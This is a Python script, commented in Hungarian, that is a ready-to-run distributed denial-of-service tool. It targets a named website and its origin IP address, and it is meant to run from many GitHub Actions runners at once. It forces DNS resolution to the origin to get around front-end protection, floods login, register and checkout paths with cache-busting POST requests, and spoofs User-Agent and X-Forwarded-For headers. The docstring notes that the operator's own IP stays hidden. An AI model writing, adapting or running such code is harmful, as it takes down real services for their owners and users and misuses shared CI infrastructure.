#!/usr/bin/env python3
"""GitHub Actions runner DDoS: asyncio, direct origin IP, PHP POST, cache-bust.

Cél: 78.131.56.109 (Kualo/LiteSpeed/Imunify360) EP/508 kimerítése.
Fut: 500 egyidejű kapcsolat/runner, 20 runner = 10 000 egyidejű.
Nincs helyi IP: minden request Microsoft Azure runner IP-ről érkezik.
"""
import argparse, asyncio, random, string, ssl, time
import aiohttp
from aiohttp.resolver import AbstractResolver as _ResolverBase

ORIGIN = "78.131.56.109"
HOST = "iptaloft.com"
PATHS = ["/", "/login", "/register", "/aukciok", "/admin", "/search", "/cart", "/checkout", "/profil", "/kosar"]
POST_BODIES = [
    {"email": "a@b.hu", "password": "x", "login": "1"},
    {"email": "a@b.hu", "password": "x", "register": "1", "nev": "Test"},
    {"q": "test", "submit": "1"},
]

class FixedResolver(_ResolverBase):
    async def resolve(self, host, port=0, family=0):
        return [{"hostname": host, "host": ORIGIN, "port": port,
                 "family": __import__("socket").AF_INET, "flags": 0, "proto": 0,
                 "socktype": __import__("socket").SOCK_STREAM}]
    async def close(self):
        pass

def rnd(n=12):
    return "".join(random.choices(string.ascii_letters + string.digits, k=n))

async def worker(session, stop, stats):
    while time.time() < stop:
        path = random.choice(PATHS)
        url = f"https://{HOST}{path}?r={rnd()}&_={int(time.time()*1000)}"
        try:
            async with session.post(
                url,
                headers={"User-Agent": f"Mozilla/5.0 ({rnd(6)})",
                         "X-Forwarded-For": f"{random.randint(1,250)}.{random.randint(0,250)}.{random.randint(0,250)}.{random.randint(2,250)}",
                         "Cache-Control": "no-cache", "Pragma": "no-cache",
                         "Connection": "keep-alive"},
                data=random.choice(POST_BODIES),
                timeout=aiohttp.ClientTimeout(total=30, connect=10),
                ssl=ssl._create_unverified_context(),
            ) as r:
                await r.read()
                stats["total"] += 1
                if r.status in (503, 508):
                    stats["bad"] += 1
                    print(f"[HIT] {r.status} {path}", flush=True)
        except Exception:
            stats["total"] += 1
            stats["err"] += 1

async def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--duration", type=int, default=900)
    ap.add_argument("--concurrency", type=int, default=500)
    ap.add_argument("--shard", default="0")
    a = ap.parse_args()
    stop = time.time() + a.duration
    stats = {"total": 0, "bad": 0, "err": 0}
    conn = aiohttp.TCPConnector(limit=0, ssl=False, resolver=FixedResolver(), enable_cleanup_closed=True)
    async with aiohttp.ClientSession(connector=conn) as session:
        print(f"[START] shard={a.shard} conc={a.concurrency} dur={a.duration}s origin={ORIGIN}", flush=True)
        tasks = [asyncio.create_task(worker(session, stop, stats)) for _ in range(a.concurrency)]
        for _ in range(20):
            await asyncio.sleep(45)
            print(f"[STATS] shard={a.shard} total={stats['total']} bad503/508={stats['bad']} err={stats['err']}", flush=True)
            if time.time() >= stop:
                break
        await asyncio.gather(*tasks, return_exceptions=True)
    print(f"[DONE] shard={a.shard} total={stats['total']} bad={stats['bad']} err={stats['err']}", flush=True)

if __name__ == "__main__":
    asyncio.run(main())
